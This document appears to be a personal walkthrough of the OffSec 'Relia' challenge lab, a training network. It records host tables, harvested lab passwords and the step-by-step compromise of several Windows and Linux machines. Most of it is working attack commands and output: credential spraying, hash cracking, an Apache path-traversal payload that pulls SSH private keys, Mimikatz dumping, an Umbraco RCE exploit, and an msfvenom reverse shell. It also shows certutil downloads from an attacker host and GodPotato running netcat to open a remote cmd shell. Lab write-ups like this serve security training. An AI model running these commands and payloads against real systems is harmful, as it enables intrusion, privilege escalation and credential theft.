## Network Diagram (DMZ)

```mermaid
graph LR
    KALI[KALI]
    NET((INTERNET))
    KALI --- NET

    NET --- WEB01[WEB01.DMZ.RELIA.COM]
    NET --- WEB02[WEB02.DMZ.RELIA.COM]
    NET --- LEGACY[LEGACY.DMZ.RELIA.COM]
    NET --- LOGIN[LOGIN.DMZ.RELIA.COM]
    NET --- EXTERNAL[EXTERNAL.DMZ.RELIA.COM]
    NET --- MAIL[MAIL.DMZ.RELIA.COM]
    NET --- DEMO[DEMO.DMZ.RELIA.COM]
```

## DMZ Host Tracker

| Host                   | IP              | Open ports                      | Foothold | local.txt | proof.txt |
| ---------------------- | --------------- | ------------------------------- | -------- | --------- | --------- |
| WEB01.DMZ.RELIA.COM    | 192.168.223.245 | 21,80,443,2222,8000             |          | ☐         | ☐         |
| WEB02.DMZ.RELIA.COM    | 192.168.223.247 | 80,135,139,443,445,3389,5985    |          | ☐         | ☐         |
| LEGACY.DMZ.RELIA.COM   | 192.168.223.249 | 80,135,139,445,3389,5985,8000   |          | ☐         | ☐         |
| LOGIN.DMZ.RELIA.COM    | 192.168.223.191 | 80,135,139,445,3389,5985        |          | ☐         | ☐         |
| EXTERNAL.DMZ.RELIA.COM | 192.168.223.248 | 80,135,139,445,3389,5985        |          | ☐         | ☐         |
| MAIL.DMZ.RELIA.COM     | 192.168.223.189 | 25,110,135,139,143,445,587,5985 |          | ☐         | ☐         |
| DEMO.DMZ.RELIA.COM     | 192.168.223.246 | 80,443,2222                     |          | ☐         | ☐         |

## Internal Hosts (fill in after pivoting)

| Host                 | IP            | Open ports | Foothold | local.txt | proof.txt |
| -------------------- | ------------- | ---------- | -------- | --------- | --------- |
| DC02.RELIA.COM       | 172.16.243.6  |            |          | ☐         | ☐         |
| INTRANET.RELIA.COM   | 172.16.243.7  |            |          | ☐         | ☐         |
| WK01.RELIA.COM       | 172.16.243.14 |            |          | ☐         | ☐         |
| WK02.RELIA.COM       | 172.16.243.15 |            |          | ☐         | ☐         |
| BACKUP.RELIA.COM     | 172.16.243.19 |            |          | ☐         | ☐         |
| PRODUCTION.RELIA.COM | 172.16.243.20 |            |          | ☐         | ☐         |
| FILES.RELIA.COM      | 172.16.243.21 |            |          | ☐         | ☐         |
| WEBBY.RELIA.COM      | 172.16.243.30 |            |          | ☐         | ☐         |


## Credentials

| User              | Password / Hash             | Source | Works on |
| ----------------- | --------------------------- | ------ | -------- |
| bo                | Luigi=Papal1963             | .248   |          |
| dnnuser           | DotNetNukeDatabasePassword! | .248   | MSSQL    |
| emma              | SomersetVinyl1!             | .248   |          |
| old               | HabitsAgesEnd123            | .248   |          |
| sa                | SAPassword_1998             | .248   | SQL      |
| mark              | !8@aBRBYdb3!                | .248   |          |
| anita             | rsa                         | .246   |          |
| mark@relia.com    | OathDeeplyReprieve91        | .247   |          |
| damon             | i6yuT6tym@                  | .14    |          |
| maildmz@relia.com | DPuBT9tGCBrTbR              | .14    |          |
| dmzadmin          | SlimGodhoodMope             | .191   |          |
| jim               | Castello1!                  | .191   |          |
| michelle          | NotMyPassword0k?            | .191   |          |
| andrea            | PasswordPassword_6          | .7     |          |
| sarah             | rsa                         | .15    |          |
| amy               | backups1                    | .15    |          |
| andrew            | Rb9kNokjDsjYyH              | .15    |          |
| mountuser         | DRtajyCwcbWvH/9             | .20    |          |
| Administrator     | vau!XCKjNQBv2$              | .21    |          |

Start with netexec smb check to reveal domain names 
```
netexec smb 192.168.223.245 192.168.223.246 192.168.223.247 192.168.223.248 192.168.223.249 192.168.223.191 192.168.223.189 192.168.223.250 

SMB         192.168.223.247 445    WEB02            [*] Windows Server 2022 Build 20348 x64 (name:WEB02) (domain:WEB02) (signing:False) (SMBv1:None)
SMB         192.168.223.191 445    LOGIN            [*] Windows Server 2022 Build 20348 x64 (name:LOGIN) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.223.250 445    WINPREP          [*] Windows 11 Build 22000 x64 (name:WINPREP) (domain:WINPREP) (signing:False) (SMBv1:None)
SMB         192.168.223.248 445    EXTERNAL         [*] Windows Server 2022 Build 20348 x64 (name:EXTERNAL) (domain:EXTERNAL) (signing:False) (SMBv1:None)
SMB         192.168.223.249 445    LEGACY           [*] Windows Server 2022 Build 20348 x64 (name:LEGACY) (domain:LEGACY) (signing:False) (SMBv1:None)
Running nxc against 8 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

Spray initial credentials `offsec:lab` against available hosts.
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.223.245 192.168.223.246 192.168.223.247 192.168.223.248 192.168.223.249 192.168.223.191 192.168.223.189 192.168.223.250 -u offsec -p lab
SMB         192.168.223.247 445    WEB02            [*] Windows Server 2022 Build 20348 x64 (name:WEB02) (domain:WEB02) (signing:False) (SMBv1:None)
SMB         192.168.223.247 445    WEB02            [-] WEB02\offsec:lab STATUS_LOGON_FAILURE 
SMB         192.168.223.250 445    WINPREP          [*] Windows 11 Build 22000 x64 (name:WINPREP) (domain:WINPREP) (signing:False) (SMBv1:None)
SMB         192.168.223.248 445    EXTERNAL         [*] Windows Server 2022 Build 20348 x64 (name:EXTERNAL) (domain:EXTERNAL) (signing:False) (SMBv1:None)
SMB         192.168.223.249 445    LEGACY           [*] Windows Server 2022 Build 20348 x64 (name:LEGACY) (domain:LEGACY) (signing:False) (SMBv1:None)
SMB         192.168.223.191 445    LOGIN            [*] Windows Server 2022 Build 20348 x64 (name:LOGIN) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.223.250 445    WINPREP          [+] WINPREP\offsec:lab 
SMB         192.168.223.248 445    EXTERNAL         [+] EXTERNAL\offsec:lab (Guest)
SMB         192.168.223.249 445    LEGACY           [-] LEGACY\offsec:lab STATUS_LOGON_FAILURE 
SMB         192.168.223.191 445    LOGIN            [-] relia.com\offsec:lab STATUS_LOGON_FAILURE 

┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec rdp 192.168.223.250 -u offsec -p lab
RDP         192.168.223.250 3389   WINPREP          [*] Windows 10 or Windows Server 2016 Build 22000 (name:WINPREP) (domain:WINPREP) (nla:True)
RDP         192.168.223.250 3389   WINPREP          [+] WINPREP\offsec:lab (Pwn3d!)
```

Login with xfreerdp. We have admin access on this machine.
```
PS C:\Windows\system32> whoami /all
USER INFORMATION
----------------
User Name      SID
============== ==============================================
winprep\offsec S-1-5-21-1668376978-2087646156-2834574368-1001

GROUP INFORMATION
-----------------
Group Name   Attributes                                 Type             SID                         
Everyone                                                      Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account and member of Administrators group Well-known group S-1-5-114    Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                                        Alias            S-1-5-32-544 Mandatory group, Enabled by default, Enabled group, Group owner
BUILTIN\Users                                                 Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\REMOTE INTERACTIVE LOGON                         Well-known group S-1-
...
...
```

`netstat -ano`. Nothing interesting.
Mimikatz to check everything
```
certutil -urlcache -f http://192.168.45.212/mimikatz.exe mimikatz.exe
```

```
mimikatz.exe
mimikatz # privilege::debug
mimikatz # sekurlsa::logonPasswords
mimikatz # lsadump::sam
```

## .248
Looks like this account was not intended to get anything. Previously we found out that EXTERNAL has a guest login. This means we could list shares.

```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ smbclient -L //192.168.223.248/ -N     

        Sharename       Type      Comment
        ---------       ----      -------
        ADMIN$          Disk      Remote Admin
        C$              Disk      Default share
        IPC$            IPC       Remote IPC
        transfer        Disk      
        Users           Disk      

┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ smbclient //192.168.223.248/transfer -N

## In smb
prompt off 
recurse on 
mget *
```

Use atom to browse around. In `transfer\r14_2022\build\DNN\wwwroot\web.config` we get mssql credentials `dnnuser:DotNetNukeDatabasePassword!`
```
  <connectionStrings>
    <add name="SiteSqlServer" connectionString="Data Source=.\SQLExpress;Initial Catalog=dnndatabase;User ID=dnnuser;Password=DotNetNukeDatabasePassword!" providerName="System.Data.SqlClient" />
  </connectionStrings>
```

In `transfer\DB-back (1)\New Folder\Emma\Documents\Database.kdbx`. We get a keepass database.

```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ keepass2john Database.kdbx > Database.txt
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt Database.txt
Using default input encoding: UTF-8
Loaded 1 password hash (KeePass [SHA256 AES 32/64])
Press 'q' or Ctrl-C to abort, almost any other key for status
welcome1         (Database)     
```
Password to keepass database is `welcome1`
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ keepassxc
```

Credentials harvested:
`bo:Luigi=Papal1963`, `emma:SomersetVinyl1!` , `Old:HabitsAgesEnd123`,  SQL: `sa:SAPassword_1998`

I will only show netexec services that show Pwn3d after this because its too wordy to include everything I try. ==🟢`1st flag:local.txt`==
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.223.248 -u emma -p 'SomersetVinyl1!'
SMB         192.168.223.248 445    EXTERNAL         [*] Windows Server 2022 Build 20348 x64 (name:EXTERNAL) (domain:EXTERNAL) (signing:False) (SMBv1:None)
SMB         192.168.223.248 445    EXTERNAL         [+] EXTERNAL\emma:SomersetVinyl1! 
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec rdp 192.168.223.248 -u emma -p 'SomersetVinyl1!'
RDP         192.168.223.248 3389   EXTERNAL         [*] Windows 10 or Windows Server 2016 Build 20348 (name:EXTERNAL) (domain:EXTERNAL) (nla:False)
RDP         192.168.223.248 3389   EXTERNAL         [+] EXTERNAL\emma:SomersetVinyl1! (Pwn3d!)
```

```
certutil -urlcache -f http://192.168.45.212/winPEASx64.exe winpeas.exe
./winpeas.exe
←[1;36m╔══════════╣ ←[1;32mUser Environment Variables ←[1;90m(T1082)←[0m←[0m
←[1;36m╚ ←[1;34mCheck for some passwords or keys in the env variables ←[1;33m←[0m
←[1;37m    COMPUTER←[0m←[1;31mNAME←[0m: ←[0mEXTERNAL
←[1;37m    USERPROFILE: ←[0mC:\Users\emma
←[1;37m    HOMEPATH: ←[0m\Users\emma
←[1;37m    LOCALAPPDATA: ←[0mC:\Users\emma\AppData\Local
←[1;37m    PSModulePath: 
...
...
←[1;37m    USER←[0m←[1;31mNAME←[0m: ←[0memma
←[1;37m    CommonProgramW6432: ←[0mC:\Program Files\Common Files
←[1;37m    CommonProgramFiles: ←[0mC:\Program Files\Common Files
←[1;37m    CLIENT←[0m←[1;31mNAME←[0m: ←[0mkali
←[1;37m    OS: ←[0mWindows_NT
←[1;37m    AppKey: ←[0m!8@aBRBYdb3!
...
...
```
In winpeas we found that the environment variable has appkey `!8@aBRBYdb3!` and another user `mark`. ==🟢`2nd flag:proof.txt`==
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ xfreerdp /v:192.168.223.248 /u:mark /p:'!8@aBRBYdb3!' /dynamic-resolution /cert:ignore
```
whoami shows external/mark so mark is local admin not domain admin. So we can only stop here.

## .245
From nmap scan, Apache httpd 2.4.49 is vulnerable to directory traversal.

```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ curl http://192.168.223.245/cgi-bin/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd
<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
</body></html>
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ curl -s --path-as-is "http://192.168.223.245/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"
root:x:0:0:root:/root:/bin/bash
...
...
offsec:x:1000:1000:Offsec Admin:/home/offsec:/bin/bash
lxd:x:998:100::/var/snap/lxd/common/lxd:/bin/false
miranda:x:1001:1001:Miranda:/home/miranda:/bin/sh
steven:x:1002:1002:Steven:/home/steven:/bin/sh
mark:x:1003:1003:Mark:/home/mark:/bin/sh
anita:x:1004:1004:Anita:/home/anita:/bin/sh
...
...
ubuntu:x:1005:1006:Ubuntu:/home/ubuntu:/bin/bash
```
User accounts: `offsec,miranda,steven,mark,anita,ubuntu`
```
./50383.sh target.txt /home/offsec/.ssh/id_ecdsa
./50383.sh target.txt /home/offsec/.ssh/id_rsa
./50383.sh target.txt /home/offsec/.ssh/id_ed25519
./50383.sh target.txt /home/miranda/.ssh/id_ecdsa
./50383.sh target.txt /home/miranda/.ssh/id_rsa
./50383.sh target.txt /home/miranda/.ssh/id_ed25519
...
...
./50383.sh target.txt /home/anita/.ssh/id_ecdsa
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAACmFlczI1Ni1jdHIAAAAGYmNyeXB0AAAAGAAAABAO+eRFhQ
13fn2kJ8qptynMAAAAEAAAAAEAAABoAAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlz
dHAyNTYAAABBBK+thAjaRTfNYtnThUoCv2Ns6FQtGtaJLBpLhyb74hSOp1pn0pm0rmNThM
fArBngFjl7RJYCOTqY5Mmid0sNJwAAAACw0HaBF7zp/0Kiunf161d9NFPIY2bdCayZsxnF
ulMdp1RxRcQuNoGPkjOnyXK/hj9lZ6vTGwLyZiFseXfRi8Dd93YsG0VmEOm3BWvvCv+26M
8eyPQgiBD4dPphmNWZ0vQJ6qnbZBWCmRPCpp2nmSaT3odbRaScEUT5VnkpxmqIQfT+p8AO
CAH+RLndklWU8DpYtB4cOJG/f9Jd7Xtwg3bi1rkRKsyp8yHbA+wsfc2yLWM=
-----END OPENSSH PRIVATE KEY-----
./50383.sh target.txt /home/anita/.ssh/id_rsa
./50383.sh target.txt /home/anita/.ssh/id_ed25519
```

Need passphrase for anita rsa.
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ ssh anita@192.168.223.245 -i anita_id_rsa -p 2222
The authenticity of host '[192.168.223.245]:2222 ([192.168.223.245]:2222)' can't be established.
ED25519 key fingerprint is: SHA256:GQaEmHWPJI92O81mRjR2XOhQZnHoshol+cm7AjTE3ms
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[192.168.223.245]:2222' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Enter passphrase for key 'anita_id_rsa': 
```

==🟢`3rd flag:local.txt`==
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ ssh2john anita_id_rsa > anita_id_rsa.hash

┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ john --wordlist=/usr/share/wordlists/rockyou.txt anita_id_rsa.hash 
Using default input encoding: UTF-8
Press 'q' or Ctrl-C to abort, almost any other key for status
fireball         (anita_id_rsa)     

┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ ssh anita@192.168.223.245 -i anita_id_rsa -p 2222                 
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Enter passphrase for key 'anita_id_rsa': fireball
```

Transfer linpeas.sh. And privesc with dirtyfrag. PwnKit did not work. ==🟢`4th flag:proof.txt`==
```
anita@lab-pwk2-student-cl2-245-ubuntu20-web01-248-173:/tmp$ chmod +x dirtyfrag 
anita@lab-pwk2-student-cl2-245-ubuntu20-web01-248-173:/tmp$ ./dirtyfrag
# whoami
root
```

## .246

As .246 has similar ssh port as .245, we can perhaps use anita credentials to login to this port as well. And we do. ==🟢`5th flag:local.txt`==
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ ssh anita@192.168.243.246 -i anita_id_rsa -p 2222
The authenticity of host '[192.168.243.246]:2222 ([192.168.243.246]:2222)' can't be established.
ED25519 key fingerprint is: SHA256:0MFjvljZrIbHdpZL/9KczShc5WmJX8Bx3kGwdShmIyQ
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[192.168.243.246]:2222' (ED25519) to the list of known hosts.
Enter passphrase for key 'anita_id_rsa': fireball
```

Dirtyfrag again for privesc. ==🟢`6th flag:proof.txt`==

Alternative:
`ss -tulpn` to reveal a listening port on local host at 8000. It is likely to be web.
On /var/crash there is `test1.php` which is likely to be hosted on the webpage. Relog the ssh with local port forwarding
```
ssh -i anita_id_rsa -p 2222 anita@192.168.243.245 -L 8000:127.0.0.1:8000
```
Replace test1.php with pentestmonkey php reverse shell then on kali browse
```
http://127.0.0.1:8000/backend/?view=../../../../../../../../var/crash/test1.php
```

Sprayed some creds. All did not work
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.243.189 -u mark -p '!8@aBRBYdb3!'
SMB         192.168.243.189 445    MAIL             [*] Windows Server 2022 Build 20348 x64 (name:MAIL) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.243.189 445    MAIL             [-] relia.com\mark:!8@aBRBYdb3! STATUS_LOGON_FAILURE 
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.243.249 -u mark -p '!8@aBRBYdb3!'
SMB         192.168.243.249 445    LEGACY           [*] Windows Server 2022 Build 20348 x64 (name:LEGACY) (domain:LEGACY) (signing:False) (SMBv1:None)
SMB         192.168.243.249 445    LEGACY           [-] LEGACY\mark:!8@aBRBYdb3! STATUS_LOGON_FAILURE 

┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.243.247 192.168.243.249 192.168.243.189 -u bo -p 'Luigi=Papal1963'
SMB         192.168.243.247 445    WEB02            [*] Windows Server 2022 Build 20348 x64 (name:WEB02) (domain:WEB02) (signing:False) (SMBv1:None)
SMB         192.168.243.247 445    WEB02            [-] WEB02\bo:Luigi=Papal1963 STATUS_LOGON_FAILURE 
SMB         192.168.243.189 445    MAIL             [*] Windows Server 2022 Build 20348 x64 (name:MAIL) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.243.249 445    LEGACY           [*] Windows Server 2022 Build 20348 x64 (name:LEGACY) (domain:LEGACY) (signing:False) (SMBv1:None)
SMB         192.168.243.189 445    MAIL             [-] relia.com\bo:Luigi=Papal1963 STATUS_LOGON_FAILURE 
SMB         192.168.243.249 445    LEGACY           [-] LEGACY\bo:Luigi=Papal1963 STATUS_LOGON_FAILURE 
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.243.247 192.168.243.249 192.168.243.189 -u emma -p 'SomersetVinyl1!'
SMB         192.168.243.247 445    WEB02            [*] Windows Server 2022 Build 20348 x64 (name:WEB02) (domain:WEB02) (signing:False) (SMBv1:None)
SMB         192.168.243.247 445    WEB02            [-] WEB02\emma:SomersetVinyl1! STATUS_LOGON_FAILURE 
SMB         192.168.243.249 445    LEGACY           [*] Windows Server 2022 Build 20348 x64 (name:LEGACY) (domain:LEGACY) (signing:False) (SMBv1:None)
SMB         192.168.243.189 445    MAIL             [*] Windows Server 2022 Build 20348 x64 (name:MAIL) (domain:relia.com) (signing:False) (SMBv1:None)
SMB         192.168.243.249 445    LEGACY           [-] LEGACY\emma:SomersetVinyl1! STATUS_LOGON_FAILURE 
SMB         192.168.243.189 445    MAIL             [-] relia.com\emma:SomersetVinyl1! STATUS_LOGON_FAILURE 
Running nxc against 3 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

Notes:
### Where `--local-auth` _does_ earn its keep

On the **domain-joined** box, MAIL. Your default run tested `relia.com\bo` (a domain account). To check whether `bo`/`emma` exist as a **local** admin on MAIL itself, you force local mode:

```
netexec smb 192.168.243.189 -u bo -p 'Luigi=Papal1963' --local-auth
netexec smb 192.168.243.189 -u emma -p 'SomersetVinyl1!' --local-auth
```

That flips the auth from `relia.com\bo` to `MAIL\bo` — a genuinely different test, and a common way to find a local admin on a domain box.

## .247

Nmap scan revealed anonymous FTP.
```
14020/tcp open  ftp?
| ftp-syst: 
|_  SYST: UNIX emulated by FileZilla
|_ftp-bounce: bounce working!
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-r--r--r-- 1 ftp ftp         237639 Nov 04  2022 umbraco.pdf
14080/tcp open  unknown
```

Login anonymously and pdf reads
```
ftp anonymous@192.168.243.247 -p 14020

• You can use the user account "mark" (@relia.com) for basic configuration of the Umbraco
instances on IIS servers (pass "OathDeeplyReprieve91").
```
`mark:OathDeeplyReprieve91` credential. Can't login anywhere.
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec smb 192.168.243.247 192.168.243.249 -u mark -p 'OathDeeplyReprieve91'  
SMB         192.168.243.247 445    WEB02            [*] Windows Server 2022 Build 20348 x64 (name:WEB02) (domain:WEB02) (signing:False) (SMBv1:None)
SMB         192.168.243.247 445    WEB02            [+] WEB02\mark:OathDeeplyReprieve91 
SMB         192.168.243.249 445    LEGACY           [*] Windows Server 2022 Build 20348 x64 (name:LEGACY) (domain:LEGACY) (signing:False) (SMBv1:None)
SMB         192.168.243.249 445    LEGACY           [-] LEGACY\mark:OathDeeplyReprieve91 STATUS_LOGON_FAILURE 
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec winrm 192.168.243.247 -u mark -p 'OathDeeplyReprieve91' 
WINRM       192.168.243.247 5985   WEB02            [*] Windows Server 2022 Build 20348 (name:WEB02) (domain:WEB02) 
WINRM       192.168.243.247 5985   WEB02            [-] WEB02\mark:OathDeeplyReprieve91
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ netexec rdp 192.168.243.247 -u mark -p 'OathDeeplyReprieve91' 
RDP         192.168.243.247 3389   WEB02            [*] Windows 10 or Windows Server 2016 Build 20348 (name:WEB02) (domain:WEB02) (nla:False)
RDP         192.168.243.247 3389   WEB02            [+] WEB02\mark:OathDeeplyReprieve91 
```

```
## Add the FQDN mapped to the IP where port 14080 is actually reachable from your Kali:
echo '192.168.243.247 web02.relia.com' | sudo tee -a /etc/hosts

## Then browse to:
http://web02.relia.com:14080

## Login with:
mark@relia.com:OathDeeplyReprieve91
```

We login to find Umbraco CMS 7.12.4 which has RCE exploit. 
```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ searchsploit -m 49488   
  Exploit: Umbraco CMS 7.12.4 - Remote Code Execution (Authenticated)
      URL: https://www.exploit-db.com/exploits/49488
     Path: /usr/share/exploitdb/exploits/aspx/webapps/49488.py
    Codes: N/A
 Verified: False
File Type: Python script, ASCII text executable, with very long lines (723)
Copied to: /home/kali/offsec/challengelab/relia/49488.py

┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ python3 49488.py -u mark@relia.com -p 'OathDeeplyReprieve91' -i http://web02.relia.com:14080 -c powershell.exe -a 'ls'                        


    Directory: C:\windows\system32\inetsrv
...
...
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$  msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.212 LPORT=5985 -f exe -o shell.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: shell.exe

┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ python3 49488.py -u mark@relia.com -p 'OathDeeplyReprieve91' -i 
certutil -urlcache -f http://192.168.45.212/shell.exe /Windows/Temp/shell.exe

./Windows/Temp/shell.exe
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ python3 49488.py -u mark@relia.com -p 'OathDeeplyReprieve91' -i http://web02.relia.com:14080 -c powershell.exe -a 'C:/Windows/Temp/shell.exe'  
```

Penelope caught shell on port 5985. ==🟢`7th flag:local.txt`==
```
C:\Windows\Temp>net user
net user

User accounts for \\

Admin                    Administrator            cloudbase-init           
DefaultAccount           Guest                    mark                     
WDAGUtilityAccount       zachary   
               
C:\Windows\Temp>whoami /all
whoami /all

USER INFORMATION
----------------
User Name                  SID                                                     
iis apppool\defaultapppool S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415

GROUP INFORMATION
-----------------
...
PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeAuditPrivilege              Generate security audits                  Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

We can try to run Godpotato. ==🟢`8th flag:proof.txt`==
```
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP"

certutil -urlcache -f http://192.168.45.212/GodPotato-NET4.exe Godpotato.exe
certutil -urlcache -f http://192.168.45.212/nc.exe nc.exe

Godpotato.exe -cmd "cmd /c C:\Windows\Temp\nc.exe 192.168.45.212 5986 -e cmd.exe"
```

Nothing in mimikatz
```
certutil -urlcache -split -f http://192.168.45.212/mimikatz.exe C:\Windows\Temp\m.exe

m.exe
mimikatz # privilege::debug
mimikatz # sekurlsa::logonPasswords
mimikatz # lsadump::sam
```

## .249

Go to webpage at port 8000.

```
┌──(kali㉿kali)-[~/offsec/challengelab/relia]
└─$ feroxbuster -u http://192.168.243.249:8000 -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -x "txt,html,php,jsp,asp,aspx,zip,odt" -k
...
...
403      GET       11l       47w      426c http://192.168.243.249:8000/phpmyadmin
301      GET        9l       30w      354c http://192.168.243.249:8000/cms/files => http://192.168.243.249:8000/cms/files/
301      GET        9l       30w      358c http://192.168.243.249:8000/cms/Templates => http://192.168.243.249:8000/cms/Templates/
200      GET       36l       82w     1117c http://192.168.243.249:8000/cms/admin.php
301      GET        9l       30w      354c http://192.168.243.249:8000/cms/media => http://192.168.243.249:8000/cms/media/
200      GET       36l       82w     1117c http://192.168.243.249:8000/cms/Admin.php
```

`http://192.168.243.249:8000/cms/admin.php` Login page. Tried `admin:admin` and entered.
At the file upload section, upload `php-ivan.php` as `shell3.pHp`. Tried pentestmonkey php shell but did not work. Go to url:
```
http://192.168.243.249:8000/cms/files/shell3.pHp
```

Reverse shell caught at penelope port 4444. ==🟢`9th flag:local.txt`==
```
C:\xampp\htdocs\cms\files>whoami /all

USER INFORMATION
----------------

User Name     SID                                         
============= ============================================
legacy\adrian S-1-5-21-464543310-226837244-3834982083-1004
...
...

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

Godpotato again.
 ==🟢`10th flag:proof.txt`==
```
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\NET Framework Setup\NDP"

certutil -urlcache -f http://192.168.45.212/GodPotato-NET4.exe Godpotato.exe
certutil -urlcache -f http://192.168.45.212/nc.exe nc.exe

Godpotato.exe -cmd "cmd /c C:\Users\adrian\Desktop\nc.exe 192.168.45.212 5986 -e cmd.exe"
```

## .14
Run winpeas. Nothing.
```
certutil -urlcache -f http://192.168.45.212/winPEASx64.exe winpeas.exe
.\winpeas.exe
```

```
C:\Users\adrian\AppData\Roaming>dir /s /b C:\Users\*.txt
...
...
C:\Users\adrian\AppData\Local\Packages\Microsoft.Windows.Search_cw5n1h2txyewy\LocalState\DeviceSearchCache\SettingsCache.txt
C:\Users\adrian\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
C:\Users\adrian\Desktop\local.txt
...
...
C:\Users\adrian\AppData\Roaming>cd Microsoft\Windows\PowerShell\PSReadLine\

C:\Users\adrian\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine>type ConsoleHost_history.txt
ipconfig
hostname
echo "Let's check if this script works running as damon and password i6yuT6tym@"
echo "Don't forget to clear history once done to remove the password!"
Enter-PSSession -ComputerName LEGACY -Credential $credshutdown /s
```

`damon:i6yuT6tym@` credentials obtained. xfreerdp with this credentials. Open file explorer and change view to show hidden folders. Under `C:/staging/.git/logs` right click and open mingw64 bash.
```
damon@LEGACY MINGW64 /c/staging/.git/logs (GIT_DIR!)
$ git log
commit 8b430c17c16e6c0515e49c4eafdd129f719fde74 (HEAD -> master)
Author: damian <damian>
Date:   Thu Oct 20 02:07:42 2022 -0700

    Email config not required anymore

commit 967fa71c359fffcbeb7e2b72b27a321612e3ad11
Author: damian <damian>
Date:   Thu Oct 20 02:06:37 2022 -0700

    V1

damon@LEGACY MINGW64 /c/staging/.git/logs (GIT_DIR!)
$ git show
commit 8b430c17c16e6c0515e49c4eafdd129f719fde74 (HEAD -> master)
Author: damian <damian>
Date:   Thu Oct 20 02:07:42 2022 -0700

    Email config not required anymore

diff --git a/htdocs/cms/data/email.conf.bak b/htdocs/cms/data/email.conf.bak
deleted file mode 100644
index 77e370c..0000000
--- a/htdocs/cms/data/email.conf.bak
+++ /dev/null
@@ -1,5 +0,0 @@
-Email configuration of the CMS
-maildmz@relia.com:DPuBT9tGCBrTbR
-
-If something breaks contact jim@relia.com as he is responsible for the mail server.
